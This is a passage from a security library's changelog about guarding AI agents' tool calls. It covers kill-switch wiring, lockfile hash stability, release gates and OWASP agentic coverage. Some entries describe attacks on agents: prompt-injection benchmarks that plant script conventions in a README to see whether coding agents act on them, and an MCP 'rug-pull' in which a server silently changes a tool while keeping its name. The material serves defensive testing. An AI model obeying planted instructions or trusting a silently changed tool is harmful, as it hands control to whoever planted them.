  clone, extended to the case that actually occurred. Drift *inside* the covered range
  still fails, including a hole below the newest tag.

  Worth stating plainly: it failed closed, blocking a release rather than waving one
  through, and the first release after it landed found it. The regression test reproduces
  the publish-checkout shape exactly. The same commit also fixes the file's "live repo"
  tests, which routed through the autouse fixture's stubs and therefore asserted on
  nothing — they now read `CHANGELOG.md` and `git tag --list` directly.

- **`airlock pack lock --verify` failed on all three packs that ship in the box.** Two
  causes, verified 2026-09-04, and the quieter one was the dangerous one.

  `_canonicalise` fell through to `repr(value)` for any type it did not recognise, and a
  function's `repr` embeds its memory address. `archived_mcp_server_advisory_defaults`
  puts a closure under `check`, so its SHA-256 **differed in every process**: the lockfile
  verified green in the run that wrote it and red in every run afterwards, seconds later.
  A control that reports drift on an unchanged bundle gets switched off.

  A callable is now canonicalised as its qualified name **plus its captured closure
  values**. The name alone would have been the careless fix: two differently-parameterised
  guard factories would collide, and a drift detector that reports *no* drift on a changed
  bundle is worse than the noise it replaced. Both directions are regression-tested.
  Anything still reaching the `repr` path with an address-bearing repr now raises
  `UnstableHashError` naming the preset, and a reference cycle is refused rather than
  recursed — refusing beats a digest that can never verify.

  Separately, `claude-code-ci` crashed outright: `cli/pack.py` and `cli/replay.py` both
  coerced every composed preset with `dict(data)`, and `stdio_guard_ox_defaults` yields a
  `StdioGuardConfig` dataclass. `hash_preset` already handled dataclasses; the coercion was
  the bug. `build_lock` / `verify_lock` now take a `Mapping[str, Any]`.

- **The kill switch froze nothing.** `KillSwitchListener` was never constructed inside the
  library — the only references outside `kill_switch/` were the CLI and the CLI dispatcher
  table — so the HMAC signing, the signed envelope, the state machine and the M-of-N quorum
  were all correct and all **inert**. Triggering the switch halted no tool call anywhere,
  while the README called it a "cluster-wide freeze".

  `@Airlock` now consults it before every other gate, including ghost-argument validation:
  a freeze means stop, not stop-after-checking-whether-the-arguments-were-well-formed.
  Blocked calls carry a distinct `BlockReason.KILL_SWITCH` rather than `POLICY_VIOLATION`,
  for the same reason the `ESCALATION_*` reasons are distinct — "an operator halted the
  fleet" and "this call is forbidden" need different responses, and collapsing them hides
  an active incident behind a routine denial.

  It stays opt-in and it is two steps: construct a `KillSwitchListener` **and**
  `registry.install()` it. Polling is bounded by `poll_interval_seconds` (5 s default — the
  interval the original spec named and never implemented), so a freeze takes effect within
  one interval rather than instantly. Transport errors keep the last known state and log,
  because a kill switch that halts every agent when its own transport hiccups is an outage
  generator; that is the opposite of this library's usual posture, so `strict=True` inverts
  it deliberately rather than by omission. `KillSwitchState.ARMED` is finally assigned.

- **The kill-switch CLI reported success for operations that reached nothing.** Every
  subcommand built a throwaway `InMemoryTransport`, published into it, printed `OK` and
  exited. `--quorum` was echoed without being parsed (`--quorum 9-of-9` was accepted) and
  `arm` printed `OK` after only checking the key length. Publishing now requires a real
  transport (`--redis-url` / `AIRLOCK_KILL_SWITCH_REDIS_URL`) and **fails** without one;
  `--quorum` is parsed and an impossible quorum rejected, with a note that the threshold is
  listener configuration and does not travel in the broadcast; `arm` reports what it
  actually did; and a new `status` subcommand reads fleet state, exiting 1 when frozen.

### Changed

- **The published null now leads the README instead of trailing the wins table.** The
  matched-pair multi-harness prompt-injection result (n = 36 per harness per arm, last
  verified 2026-08-26) sits above the block-rate table on the first screen, wording
  unchanged. A benchmark section that shows the wins first and the nulls after the fold
  reads as marketing regardless of what the nulls say; the ordering was the only thing
  standing between a reviewer and the honest summary of what this library has and has not
  measured.

- **Two README capability claims reconciled with the code — by fixing the code.** Writing
  the two doc pages found that `policy_bundle.lock` could not honour "`Cargo.lock`
  semantics" (whose defining property is reproducibility) and that `airlock kill-switch`
  was not a "cluster-wide freeze" (nothing consulted the listener, and no transport left
  the process). Both claims were first cut back to what the code did, then the code was
  fixed and the rows rewritten to the new truth: the lockfile round-trips, and the switch
  is wired into the call path with a real Redis transport. What the rows no longer do is
  imply either is automatic — the switch is opt-in per process, and the lockfile digest
  covers a check function's captured config rather than its body.

- **`docs/cli/kill-switch.md` and `docs/cli/policy-bundle-lock.md` rewritten** to the fixed
  behaviour, keeping the before/after on the record. Their limits sections are now the
  *remaining* limits: the lockfile digest does not cover a check function's body (only its
  captured config), `airlock_version` is recorded but not enforced, the lockfile is
  unsigned, and the TOML parser accepts a restricted grammar; the kill switch has no replay
  protection, freezes within a poll interval rather than instantly, and fails open on
  transport errors by default.

- **`CLAUDE.md` corrected.** It claimed the repo-specific gates "each also runs in CI",
  which is not true of `check-changelog` / `check-changelog-release`: those are
  release-time targets referenced by no workflow, and the former is red by design while
  work accumulates under `[Unreleased]`.

### Added

- **`docs/cli/kill-switch.md` and `docs/cli/policy-bundle-lock.md`**, the two documented
  surfaces that had no page, both linked from the README and added to the docs nav. Each
  states what is *not* wired before describing what is, and both limits sections are
  findings from writing them rather than restatements of the code comments:

  - `airlock pack lock --verify` **fails on all three packs that ship in the box**, verified
    2026-09-04. `claude-code-ci` crashes during generation (`TypeError: 'StdioGuardConfig'
    object is not iterable` — the CLI coerces every composed preset with `dict(data)`, and
    one preset is a dataclass). `copilot-agent-ci` and `gemini-cli-ci` generate a lockfile
    that fails its own verification seconds later, because
    `archived_mcp_server_advisory_defaults` carries a closure under `check` and
    `_canonicalise` falls back to `repr()`, which embeds the function's memory address — so
    the SHA-256 differs in every process. Not fixed here; documented, with the cause
    located.
  - The kill switch's `KillSwitchListener` is never consulted in the `@Airlock` call path,
    the NATS/Redis/S3 transports are stubs that delegate to an in-process queue, the CLI's
    `trigger`/`reset` publish into a transport discarded at process exit, `--quorum` is
    echoed but never enforced (`--quorum 9-of-9` is accepted), `KillSwitchState.ARMED` is
    never assigned, and there is no replay protection on the signed envelope. The HMAC
    signing, the envelope, the listener state machine and the M-of-N quorum are real, and
    the page's example exercises those end to end.

- **A dated status block at the top of the task-conditioned least-privilege
  pre-registration.** Checked 2026-09-04: arXiv:2608.18351 still shows `[v1] 18 Aug 2026`
  with no linked code or data and no authors' repository, so the study remains blocked on
  artifact access, waiting since 2026-09-01. A pre-registration carrying no dated status is
  indistinguishable from an abandoned one, and the argument for pre-registering at all is
  that it is not abandoned.

- **`RedisStreamTransport`** (`[redis]` extra) — the first kill-switch transport that
  actually leaves the process. Backed by a Redis **stream**, not pub/sub, because pub/sub
  is fire-and-forget: a worker starting *after* the trigger would never see it and would
  come back up unfrozen mid-incident. A stream is durable and ordered, so a cold-starting
  worker replays from `0-0`, sees the trigger and freezes itself; replay is safe because
  the listener is idempotent, and a reset submits a *keyid* into a set so one operator's
  vote never advances the quorum on its own. Each process keeps its own cursor.
  `NATSTransportStub`, `S3TransportStub` and the now-deprecated `RedisTransportStub` remain
  process-local stubs, and now say so.

- **32 regression tests** in `tests/pack/test_lock_hash_stability.py` and
  `tests/kill_switch/test_kill_switch_wiring.py`. Neutering either fix fails 8 of them. The
  hash-stability suite spawns real interpreters for its cross-process check, because an
  in-process comparison passes on address reuse and would have missed the bug entirely.

## [0.8.85] - 2026-09-03

### Added

- **A third condition in `check_registry_parity.py`: the CHANGELOG documented a release that
  was never tagged.** The newest dated `## [x.y.z] - YYYY-MM-DD` heading is compared against
  the newest `vX.Y.Z` git tag, and more than one release cycle of separation fails.

  The mechanism, stated plainly, because it is the point and not the incident: **a guard
  that only checks one direction of drift is a guard against one kind of mistake.** The two
  conditions added on 2026-08-31 (`0085d3f`) compared the declared version against PyPI —
  one direction, the one that had just burned us. On 2026-09-02 the repo wrote and dated a
  full `## [0.8.84] - 2026-09-02` section and never cut the tag, and nothing was red:
  `check_version_tagged.py` grants a one-commit grace and the bump commit *was* `HEAD`;
  `check_changelog_heading.py` found its heading and stopped there; and this gate's own
  distance check saw the single release of separation that is normal between a bump and a
  release. Three green gates, one documented release nobody could install. The same two
  surfaces can disagree in more than one way, and covering the direction that burned you
  last time says nothing about the others.

  **What it does not catch, on the record.** At `MAX_DOCUMENTED_AHEAD = 1` this would *not*
  have failed on 2026-09-02 itself. One dated section ahead of the newest tag is the
  ordinary state for the minutes between writing the release commit and pushing the tag, and
  a gate that fires there fires on every release and is switched off within a week. What it
  catches is the next one: the moment an `0.8.85` section is written while the tags still
  stop at `v0.8.83`, the untagged `0.8.84` becomes visible and the gate fails. The
  single-cycle stall is condition 2's job — its `MAX_UNPUBLISHED_DAYS` age check on the
  pyproject-vs-PyPI axis would have reddened the 2026-09-02 drift on 2026-09-05. The three
  conditions compose: distance catches the gap, age catches the stall, this catches
  documentation that ran ahead of what shipped.

  Lenient in every indeterminate direction, like the rest of the gate: no dated headings, no
  release tags (`publish.yml` checks out without `fetch-tags`, so this is its routine state),
  or an unparseable pair all pass rather than redden. A tag *ahead* of the CHANGELOG is
  deliberately not covered here — that is `check_changelog_heading.py`'s seam, and two gates
  with one owner is worse than one.

  21 new tests (25 to 46 in `tests/test_registry_parity_gate.py`), including a fixture
  CHANGELOG documenting `0.8.85` against tags stopping at `v0.8.83`. Neutering the condition
  fails 5 of them, which is the check that the tests witness the failure rather than
  describe it.

### Changed

- **README leads with the limitation instead of burying it.** The head-to-head
  pre-registration filed 2026-09-01 (`1dd00f5`) was reachable only from the documentation
  table near line 1678. Its single strongest claim is a limitation, so that is what now sits
  in the opening: there is no head-to-head against task-conditioned least-privilege
  post-training (arXiv:2608.18351), nobody has run this library's gate on those 500 held-out
  tasks, and the honest claim is complementarity rather than superiority. The sentence is
  `PRIOR_ART.md`'s own, on the record since `222e187` (2026-08-25); no adjective was added to
  soften it, and the note that the protocol cannot run until the authors release their
  harness and task set is stated in the same breath rather than left as an absence.

## [0.8.84] - 2026-09-02

### Added

- **`mcp_spec/tool_definition_pin_guard.py`, closing the ASI04 rug-pull leg.** A tool is
  approved once, then pinned by a `sha256` digest over its `name`, `description` and
  `inputSchema`. If the same server later serves the same name with a different contract,
  the call is refused and the decision names which field moved.

  This gap was verified absent before it was filled. `attested_admission` gates on
  `allowed_tools: frozenset[str]`, which is a set of tool *names*, and it checks membership
  by name. So a server could keep the name `send_report` and change what it does. A grep for
  tool-definition hashing or pinning returned nothing anywhere in the tree. The mechanism is
  not new to this repo. `mcp/cimd.py` already pins a Client ID Metadata Document and denies
  on drift. This points the same mechanism at a different object.

  Deny-by-default, with no trust-on-first-use. An unapproved tool is refused, not learned. A
  rotation is never accepted automatically. The only way forward is another explicit
  `approve()`, which is an operator decision.

  `policy_presets.mcp_tool_definition_pin_defaults` is registered, tagged `ASI04`, and brings
  the preset count to 77. 23 tests cover both directions. Positive fixtures are description
  drift, schema widening, a reopened `additionalProperties`, multi-field drift and the
  unpinned case. Benign fixtures assert that key reordering, unpinned sibling keys and a
  re-approved rotation are all allowed, because an over-firing supply-chain control is one
  that gets switched off.

- **`tests/owasp_agentic_coverage/test_readme_docs_parity.py`.** The OWASP matrix is published
  twice, in `README.md` and in the generated `docs/owasp-agentic-2026-coverage.md`. The
  byte-diff test protected the generated copy from drifting away from its own YAML source.
  Nothing protected the two surfaces from drifting away from each other.

  The gate compares the risk ID set and the coverage label per ID, which is the security
  claim, plus the risk name after normalising presentation. `Memory & Context Poisoning` and
  `Memory and Context Poisoning` are the same row and both spellings are live today. Module
  lists are deliberately not compared, because the README cites every contributing module and
  the YAML schema holds exactly one per risk. Comparing those would produce a permanently red
  gate, and a permanently red gate gets deleted.

  Five seeded-mismatch tests assert the comparison actually fails, since a parity gate nobody
  has watched fail is the defect it exists to prevent. Verified by flipping the live ASI04
  row to Full and confirming the failure names the coverage disagreement.

### Changed

- **ASI04 stays Partial, and the legend now explains what that means.** The question was
  whether ASI04 is Partial because coverage is incomplete or because part of it is
  architecturally out of scope. The evidenced answer is both, and the README was describing
  the split in the wrong place.

  A fourth legend category is added: **out of scope (boundary)**. Some sub-behaviours are not
  unimplemented, they are unobservable from where this library runs. Calling those "Partial"
  implies a gap that more work here would close, and more work here would not. Three ASI04
  legs move into it, each naming the layer that can cover it. Model checkpoint compromise
  goes to model signing at load time, because airlock never sees weights. On-disk package
  compromise, such as the 2026-08-04 `keyv` npm worm, goes to build and CI scanning. AIBOM
  and SCA inventory goes to the build pipeline.

  The coverage label itself is unchanged. Moving a row to Full because the awkward parts were
  relabelled would be the flattering answer rather than the honest one.

- **The ASI04 row now credits what already shipped.** The row cited the STDIO sanitizer, the
  CVE suite, session integrity and the config pin. It did not cite three guards that were
  already in the tree and are squarely ASI04. `description_manifest_guard` handles tool and
  description poisoning, and its own docstring calls it "the classic tool-poisoning shape".
  `schema_ref_guard` handles schema poisoning, where a fetched document can redefine the
  contract after review. `attested_admission` handles signed-clearance provenance. The row
  was understating the library, which is a less common failure here than overstating it, but
  it is still a matrix that did not match the code.

- `ROADMAP.md` moves the ASI04 item out of Next, recording what was implemented, what was
  reclassified as a boundary, and that issue #124 was closed on 2026-08-06 without the
  coverage being raised.

### Added

- **A gate that compares the declared version to the registry, not to the repo.**
  `scripts/check_registry_parity.py`. On 2026-08-31 `pyproject.toml`,
  `agent_airlock.__version__`, the README badge and a written `## [0.8.83]` section all
  said 0.8.83 while PyPI served 0.8.82, and nothing was red — because every version check
  the repo owned compares one repo-internal surface to another (`check_version_tagged.py`
  against the git tags, `check_changelog_heading.py` against the CHANGELOG, the
  `__init__`/`pyproject` parity test against the build metadata). All three passed. The
  repo was perfectly consistent about a version nobody could install.

  Two conditions, both only live while the repo is ahead: **more than one release ahead**
  of PyPI (an earlier version was declared and never published), and **more than
  `MAX_UNPUBLISHED_DAYS = 3` unpublished** (the bump commit's own date says the release was
  forgotten rather than in flight). A clean minor or major rollover counts as one release,
  so a legitimate `0.9.0` does not trip it. The registry being *ahead* of the repo fails
  too, with its own message.

  Lenient by construction, following `check_version_tagged.py`: an unreachable PyPI, an
  unparseable version, or a shallow checkout with no bump commit all print a note and pass.
  A registry outage that turns the repo red is how a gate gets switched off.

  `--distance-only` drops the age check, and that split is the design rather than a
  convenience. At publish time the repo is *always* ahead of the registry — that is what
  publishing means — so the age half would fail the very release that resolves it. A gate
  that blocks its own remedy is a deadlock. So `ci.yml` runs the full check in the existing
  `version-tag-guard` job (main pushes, where the drift lives) and `publish.yml` runs
  `--distance-only` beside the benchmark-freshness gate, where it still catches a release
  that silently skips a version.

- `tests/test_registry_parity_gate.py` — 25 tests, none of which touch the network. They
  seed synthetic versions rather than asserting today's real pair passes: the live pair is
  equal for most of the repo's life, so it would pass just as happily if `evaluate` were
  `return []`. The regression test is the literal 2026-08-31 state (repo 0.8.83, PyPI
  0.8.82, five days unpublished) and it fails, as does the seeded-ahead path through
  `main()`. `--distance-only` on the same seed is asserted to *pass*, pinning the
  no-deadlock property.

  Adding them moved a published number, so the README TEST-BADGE was regenerated
  (**4,164 → 4,189**) and the five `docs/distribution/` submission drafts that quote it were
  refreshed to match. `tests/test_numeric_claim_parity.py` failed on all five until they
  were, which is that gate working rather than a chore discovered by reading.

### Registered

- **Pre-registered the head-to-head this repo has been naming as absent since 2026-08-25.**
  [`docs/studies/task-conditioned-least-privilege-head-to-head.md`](docs/studies/task-conditioned-least-privilege-head-to-head.md),
  **registered 2026-09-01 against repo state `0085d3f`, with no data collected.**
  `PRIOR_ART.md` has said since `222e187` that *"there is no head-to-head... the honest claim
  is complementarity and not superiority"*. This is the protocol for removing that sentence,
  fixed before the numbers exist.

  **The date is the point.** A protocol published before the data is a credibility asset; the
  identical document written afterwards is a rationalisation, and the only thing separating
  them is a timestamp on the record. So the registration section names the parent commit, the
  pinned airlock version, and states plainly that no data has been collected — and the file
  itself explains that a document cannot contain the hash of the commit that introduces it,
  naming the `git log --diff-filter=A` invocation that recovers it. If the commit adding the
  protocol is ever the same commit that adds a result, it was not a pre-registration.

  Fixed in advance: the question (phrased so a null is publishable), the four-cell matched
  design, **the in-envelope benign control** and the pre-committed rule that a control firing
  *withdraws the interpretation* rather than the number, the primary metric (the exact number
  `PRIOR_ART.md` already named as unmeasured), the stopping rule, and a table of results that
  would make this library look worse with a 14-day commitment to publish them anyway.

  Two admissions the protocol makes against itself, both computed from
  `benchmarks/harness_injection/power.py` rather than asserted: at n = 2,896 the design
  **cannot resolve a halving** of the 0.79% residual (12/2,896 overlaps the gate-off
  interval), and the paired statistic it requires — McNemar exact — **does not exist in this
  repository yet**, so it must be implemented and tested before the run rather than chosen
  after seeing the data. The publishable null is bounded: zero discordant pairs would cap the
  gate's marginal benefit at 95% **[0.00%, 0.13%]**.

  **The study cannot run today, and says so.** Checked 2026-09-01: arXiv:2608.18351 ships no
  public code, weights, harness or task set, and is under IEEE review. Execution is gated on
  artifact access, and reimplementation is explicitly ruled out as a route to a head-to-head —
  a reproduction of their method is not their system, and may not be used to retire the
  no-head-to-head sentence.

### Fixed

- **The CI `docs` job caught a link pattern nothing local was watching.** The
  pre-registration first landed linking out of the docs tree (`../../PRIOR_ART.md`,
  `../../BENCHMARK.md`, and two `benchmarks/harness_injection/*.py` files). `check_links.py`
  passed, because it resolves relative links from the **repo root** and those targets exist
  there. `mkdocs build --strict` does not: it resolves within `docs/` only, where a link that
  leaves the tree is a warning and a warning is a failure. Five warnings, one red job, eight
  green ones.

  Converted to absolute `blob/main` URLs, which is what every other `docs/` page already does
  for root-level and source files — that new file was the only one in the repo using the
  `../../*.md` form. Added `make check-docs` so the gate has a local entry point: the two
  checks look interchangeable and are not, and the comment on the target says which one
  catches what.

### Changed

- **README positioning sharpened against the 2027 protocol direction.** Three sentences at the
  top of *Where this sits*, all dated and linked rather than asserted: the
  [MCP roadmap](https://modelcontextprotocol.io/development/roadmap) (updated **2026-08-22**)
  targets DPoP, Workload Identity Federation (SEP-1933) and RFC 8693 token exchange for the
  protocol itself alongside progressive tool discovery, and the platform gateways already hold
  the network boundary — Azure API Management extended `llm-content-safety` over MCP
  tool-call arguments and A2A payloads at Build 2026, and AWS Bedrock AgentCore Gateway ships
  ingress and egress authentication with human-approval gates.

  The framing is deliberately **not** defensive: identity and transport moving up the stack is
  stated as a good thing, with no claim that the gateways are inadequate. What is claimed is a
  different layer, named precisely — identity answers *who is calling*, a gateway answers *may
  this call pass*, and neither answers whether a specific argument in a specific tool call is
  well-formed, in-contract and free of arguments the model invented, because that needs the
  tool's own `inputSchema` at the moment of invocation.

  Claim surface re-checked for anything contradicting it: nothing in `README.md` or `docs/`
  claims to replace a gateway, an identity layer or OAuth, and no self-branding as a firewall
  survives — the de-branding landed in v0.6.x and is held by
  `test_shipped_source_and_docs_do_not_self_brand_as_firewall`. The remaining "firewall"
  strings are CHANGELOG history, other vendors' product names, and distribution guidance
  saying not to use the word.

### Verified

- **0.8.83 smoke-tested against the published wheel**, in a clean venv from
  `pip install --no-cache-dir agent-airlock==0.8.83` — not a local build. Seven checks
  through a real preset path: the registry loads (76 active), `owasp_mcp_top_10_2026_policy`
  builds a `SecurityPolicy`, an allowlisted tool executes, an invented `exfiltrate_to`
  argument is stripped before the tool sees it, strict validation refuses to coerce
  `"not-an-int"`, and an unlisted tool is denied. 7/7.

- **Every published injection figure reproduces from the tag.** `power.py` extracted from
  `v0.8.83` (byte-identical to the working tree) and run on the clean venv's interpreter,
  stdlib only: 0/36 → **[0.0%, 9.6%]**, 0/72 → **[0.0%, 5.1%]**, `codex`'s matched arms
  `[1,35; 0,36]` → **p = 1.00**, and the benign control 1/36 → **[0.5%, 14.2%]**. All four
  match the published strings exactly. No number moved, so `BENCHMARK.md` and
  `PRIOR_ART.md` are untouched.

  Recorded because it is a standing confusion: these functions are **not** importable from
  the installed package. `from agent_airlock.power import ...` raises `ModuleNotFoundError`
  and always will — the wheel ships `packages = ["src/agent_airlock"]`, and `benchmarks/`
  is repo tooling. Nothing published claims otherwise (`docs/benchmarks/injection-multi-harness.md`
  already points at `benchmarks/harness_injection/power.py`), so there is no false claim to
  retract; a benchmark figure is reproduced from a checkout at the tag, which is what the
  README's reproduce line already tells you to do.

## [0.8.83] - 2026-08-26

**The matched-pair injection null now has enough sample to mean something — and the benign
control fired for the first time.** Re-run at `--trials 18`: 144 cells, n = 36 per harness
per arm, no exclusions.

### Benchmarks

- **The injected arm is 0/36 for both harnesses**, 95% Wilson **[0.0%, 9.6%]** per harness
  per arm and **[0.0%, 5.1%]** pooled (0/72) — meeting the n = 35 target the 2026-08-15 run
  named as its own requirement, down from **[0.0%, 39.0%]** at n = 6. At this sample a true
  5% action rate escapes notice 16% of the time rather than ~74%. `claude-code` **2.1.246**
  and `codex` **codex-cli 0.147.0**; bug fixed in 144/144 cells, suite run in 141/144.

- **`codex` acted on the benign control once (1/36) — the first live control in four runs.**
  Every previous run had a dead control on every harness, which is precisely why a zero on
  the injected arm could never be read as resistance. This breaks that symmetry for one
  harness: `codex` demonstrably *does* act on a README-planted script convention, so its
  injected zero is a choice rather than blanket indifference to the channel.

  **It is not evidence that `codex` distinguishes the two.** Fisher exact on its matched arms
  gives **p = 1.00** — with one event across two equal arms the event is equally likely to
  land on either side. An asymmetry visible in a table is not an asymmetry the data supports,
  and the published write-up says so next to the table rather than leaving a reader to infer
  significance from a lopsided-looking row.

- **The comparison is not a clean n increase.** `claude-code` moved **2.1.233 → 2.1.246**
  between the published null and this run. The tighter interval belongs to 2.1.246; the
  earlier interval stands for 2.1.233 and is **not** narrowed retroactively. Stated in the
  README row, the docs page and the run history rather than left for a reader to notice.

### Fixed

- **The results renderer published a false sentence on this run.** Its null-control warning
  is scoped per-harness, but the prose inside it was fixed text reading *"both harnesses are
  indifferent to a README-planted script convention"*. With one live control that was simply
  untrue of the run being described — the same failure the run-2 postmortem named, which was
  presenting two different zeros identically. The prose is now generated from the harness
  list, and a run with a live control additionally renders a block stating what that
  establishes (the channel is not universally ignored) and what it does not (discrimination,
  p = 1.00). Four tests pin it, including one asserting the "both harnesses" wording still
  appears when both controls really are dead.

### Added

- `power.wilson_interval(successes, n)` — the general two-sided Wilson score interval. Every
  interval published through 2026-08-15 was a zero-event case, which has a closed form; the
  live control needs the general one. Tested to reproduce the closed form exactly at every n
  the docs quote, so the two derivations cannot silently disagree.
- `power.fisher_exact_two_sided(a, b, c, d)` — exact test for the matched arms, stdlib
  `math.comb` only. The repo's rule is that published percentages come from code; a published
  claim about *significance* should not be the exception.

### Changed

- **OWASP Agentic matrix re-verified on ship day (2026-07-28 → 2026-08-31).**
  `test_not_stale_on_ship_day` went red at 34 days against its 30-day window, which is the
  gate working: it blocks a tag while the matrix is unverified. Re-verification was performed
  rather than the date bumped — all ten guard modules import, all four referenced presets are
  live in `policy_presets.list_active()`, every `test_path` exists, and the only substantive
  change to a mapped module in the window (`context.py` via e71e751) is a pure addition, so
  no row's claim moved. ASI03's advisory URL still reads
  `.../specification/2026-07-28`; that is an MCP spec revision, not a verification date, and
  it is deliberately not stamped. `docs/owasp-agentic-2026-coverage.md` regenerated to
  byte-match.

## [0.8.82] - 2026-08-25

**A credibility record, not a feature. No public API surface changes** — this release adds
one documentation file and the gate that keeps it accurate.

### Documentation

- **`PRIOR_ART.md` records arXiv:2608.18351** (Alexander Tu, Michael Tu; submitted
  18 Aug 2026 — *Task-Conditioned Least-Privilege Learning for Executable Terminal and MCP
  Agents*), including its **98.48% vs 64.36%** safe-success figures — 2,896 evaluation
  episodes spanning all 500 held-out tasks, after post-training Qwen3.5-4B over 1,500 tasks
  — its reduction of excess-authority error events **from 4.56% to 0.79%**, and its own
  conclusion that learned restraint "does not replace permission gates and sandboxing".
  **It states where this library has run no head-to-head against it:** nobody has run this
  gate on their 500 held-out tasks, so the honest claim is complementarity and not
  superiority.

  The record quotes **both** halves of the abstract on purpose, including its opening claim
  that "Traditional permission gating systems alone for validating agent environments are
  insufficient" — the half that does *not* flatter this library. Quoting only the closing
  sentence would have misrepresented a paper arguing that neither layer suffices alone.

  Linked from `README.md` and from `BENCHMARK.md`. The BENCHMARK.md pointer is emitted by
  `scripts/generate_benchmark.py` rather than hand-written, because that file is generated
  and a hand-edit would be erased by the next `make benchmark`.

- The paper is **not** added to `docs/owasp-agentic-2026-coverage.md`, which was the
  obvious candidate. That matrix is generated from `agentic_coverage.yaml` and byte-diffed
  by a test; every row maps a risk id to a **guard module, a preset and a test path in this
  repository**, and a paper has none of the three. A row would have required inventing them
  or widening a machine-checked schema to hold a citation. The reasoning is written down in
  `PRIOR_ART.md` instead of left implicit.

### Added

- `tests/test_prior_art_record.py` — 17 tests gating the verbatim quotes, every recorded
  figure, and the two sentences a later edit would most likely soften: the no-head-to-head
  statement, and the abstract's opening claim about permission gating. A drifting quote of
  someone else's result is a misattribution rather than a typo, and nothing else in the
  suite would have caught it.

## [0.8.81] - 2026-08-22

**Repository hygiene. The published artifact is byte-for-byte unaffected** — neither of the
things removed here was ever in the wheel or the sdist, and that was verified by building
both and inspecting them rather than assumed. Recorded as a release anyway because this
repo's gates tie the version, the changelog and the badge together, and skipping the entry
would be the drift those gates exist to catch.

### Removed

- **The committed `site/` directory — 135 files, 7.1 MB.** It was a second copy of the
  mkdocs build that nothing served: GitHub Pages is configured to publish the **`gh-pages`
  branch** (verified via the Pages API: `source.branch: gh-pages`, `source.path: /`), and
  `mkdocs gh-deploy --force` rebuilds that branch from `docs/` on every push to `main`. The
  committed copy was therefore a duplicate artifact that drifted quietly between releases —
  **99 of its files were out of date** against a fresh build when it was removed, and its
  last commit was six days older than the live site. `site/` is now in `.gitignore`, so a
  local `mkdocs build` cannot re-commit it, and `CLAUDE.md` no longer describes it as
  committed build output.
- **48 stale local branches**, leaving only `main` and `gh-pages`. Thirty were heads of
  merged pull requests that squash-merge leaves looking permanently unmerged; eighteen were
  already ancestors of `main` and were removed with `git branch -d`, which refuses anything
  unmerged.

  Worth recording because the naive version of this is dangerous: `git branch --no-merged
  main` listed **31** branches, and the 31st was **`gh-pages`** — the branch serving the
  live documentation. Every branch was checked against the merged-PR list before deletion
  and `gh-pages` was excluded explicitly; the docs site was confirmed still returning HTTP
  200 afterwards.

## [0.8.80] - 2026-08-22

A backlog-clearing release. No library behaviour changes. Every item came out of a sweep for
work this repo had recorded as pending, or was publishing without anything watching it.

### Fixed

- **Nine dead links across eight targets in the README.** `docs/API.md`,
  `docs/attest/receipt.md` (×2), `docs/cli/console.md`, `docs/pack/policy-bundle-lock.md`,
  `docs/studio/quickstart.md`, `docs/graph.md`, `docs/policy-as-prompt.md`,
  `docs/kill-switch.md` — two of those directories (`docs/pack/`, `docs/studio/`) had never
  existed. Every one sat in the README's own documentation table, so the reader most likely
  to click them was the reader deciding whether to trust the project. The features are all
  real; only the doc pages were missing, so each link now points at something that exists
  (`docs/api/airlock.md`, `docs/attest/layer-contract.md`, or the source module).
  **Seven shipped features still have no doc page** — that is now a roadmap item instead of
  eight 404s.
- **The CVE catalog was publishing 12 of 31 CVE-numbered regressions.** The generator
  skipped any module whose docstring header it could not parse, warned, and **exited 0** —
  while `marketplace.json` told readers to "see the generated catalog" to substantiate a
  count of 38. The link did not support the claim and nothing failed. The parser now accepts
  the four header shapes actually in the tree and harvests URLs / CVSS already present in
  each docstring, so **the catalog went 12 → 31** without a single fabricated field: a module
  with no CVSS anywhere renders an em dash.
- `CVE-2026-42271` carried **CVSS 8.7** in its docstring and **8.8** in the README. Both are
  right — 8.7 is v4.0, 8.8 is v3.1 — and neither said so. Now labelled. Its CISA KEV date was
  also off by one (2026-06-09 → **2026-06-08**, per NVD).
- Three `# nosec` suppressions were reported as unexplained by an audit script; on inspection
  all three carry their reason on the preceding line. The claim was corrected, not the code.

### Added

- **`scripts/check_links.py` — a dead-relative-link gate**, wired into the CI docs job and
  `make check-links`. Nothing checked links, which is exactly why eight of them rotted; this
  is the same shape of fix as the benchmark-freshness gate (v0.8.75) and for the same reason.
  Relative links only — fetching external URLs would make it flaky on rate limits rather than
  on repo defects. 27 tests, including the false-positive cases that would otherwise get the
  gate switched off within a week (fenced Python whose `preset["check"](args)` looks like a
  link, inline code, bare anchors, directory targets).
- **The catalog generator now fails closed.** `--check` raises `UnparseableCVEModule` and
  exits 1 when any `test_cve_*.py` cannot be read, instead of publishing it as absent.
  `--write` stays lenient so an author mid-edit can still regenerate. 20 tests.
- **The pytest-benchmark suite now runs in CI.** It is `--ignore`d by the default addopts, so
  before this release it ran only via `make bench` — which no CI job called. It could break
  silently, and the README quotes its median-84µs figure for the full `@Airlock` path.
  Deliberately **not** a latency threshold: shared runners are noisy enough that
  `--benchmark-compare-fail` would flap, and a gate that flaps is a gate that gets switched
  off. This asserts the suite still executes and still produces numbers.

### Changed

- The published CVE claim now states the split it actually has: **38 regression modules, of
  which 31 are CVE-numbered and listed in the catalog.** The other seven are advisory
  regressions with no CVE id of their own, plus umbrella modules whose CVEs already appear.
  Forcing those into a table keyed by CVE id would have meant inventing ids or leaving blank
  keys. Both numbers are asserted by `tests/test_cve_catalog_gate.py`.
- **`SECURITY.md`'s audit block was seven months stale** ("Last audit: 2026-01-31") and still
  listed B110/B105 findings that no longer appear. Re-run and re-dated **2026-08-22** with
  the exact command CI uses: 48,420 LOC scanned, **0 high / 0 medium / 0 low**, 29 `# nosec`
  suppressions each carrying a stated reason. It now reports what the scanner returns rather
  than reconstructing why each historical finding cleared.
- **`CLAUDE.md` had three checkboxes marked pending that had already shipped** — file
  mounting (`sandbox.mount_files()`), Redis-backed distributed rate limiting
  (`redis_rate_limit.py`, the `[redis]` extra, its own test module), and performance
  benchmarks in CI (true as of this release). Its "Current Version" line read **v0.5.0**
  while the package was v0.8.79; it is now a pointer to `__version__` rather than a number
  that can rot.
- GitHub Actions bumped off the Node 20 deprecation: `checkout@v4→v5`,
  `setup-python@v5→v6`, `upload-artifact@v4→v5` (17 pins). Each tag was verified to exist
  upstream before shipping, because a bad action pin fails every job.

### Notes

- **The published nulls remain untouched** — the 0/24 injection null, the n=6 multi-harness
  null with its [0.0%, 39.0%] interval, and the AgentDojo subset intervals.
- Three roadmap items are **not** done and cannot be closed from here: the AgentDojo
  cross-family run and the `--trials 18` injection run both need real API budget, and the
